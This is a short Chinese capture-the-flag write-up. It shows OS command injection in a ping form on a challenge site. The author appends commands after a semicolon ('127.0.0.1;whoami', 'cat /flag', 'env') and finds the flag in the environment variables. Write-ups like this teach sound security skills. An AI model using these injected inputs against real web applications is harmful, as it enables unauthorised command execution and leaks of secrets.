# DD加速器
访问 http://靶机地址/
点击<button>开始体检</button>；输出：

    PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
    64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.025 ms

    --- 127.0.0.1 ping statistics ---
    1 packets transmitted, 1 received, 0% packet loss, time 0ms
    rtt min/avg/max/mdev = 0.025/0.025/0.025/0.000 ms
    
网页中可更改项目有
* 游戏大区
* 加速模式
* 目标地址（默认127.0.0.1）

尝试发现更改游戏大区和加速模式并无意义

查看到
>提示：本结果由系统命令 ping 产生

怀疑输入地址后点击开始体验会执行`ping 目标地址`，并输出全部内容

已知可以用 **;** 来分隔每个可执行语句，输入`127.0.0.1;whoami`,发现输出内容多了一条：
>www-data

确定可行，那么输入`127.0.0.1;cat /flag`,输出：
>flag{not_here!}

格式类似，尝试提交，失败

开始尝试一些经典的flag隐藏处，首先尝试环境变量，输入`127.0.0.1;env`，输出：

>PHP_EXTRA_CONFIGURE_ARGS=--with-apxs2 --disable-cgi
>APACHE_CONFDIR=/etc/apache2
>HOSTNAME=engine-1
>PHP_INI_DIR=/usr/local/etc/php
>ECI_CONTAINER_TYPE=normal
>SHLVL=1
>PHP_EXTRA_BUILD_DEPS=apache2-dev
>PHP_LDFLAGS=-Wl,-O1 -pie
>APACHE_RUN_DIR=/var/run/apache2
>ICQ_FLAG=**flag{Flag内容}**
>PHP_CFLAGS=-fstack-protector-strong -fpic -fpie -O2 >-D_LARGEFILE_SOURCE -D_FILE_OFFSET_BITS=64
>PHP_VERSION=7.2.34
>……

找到flag，格式类似，尝试提交，成功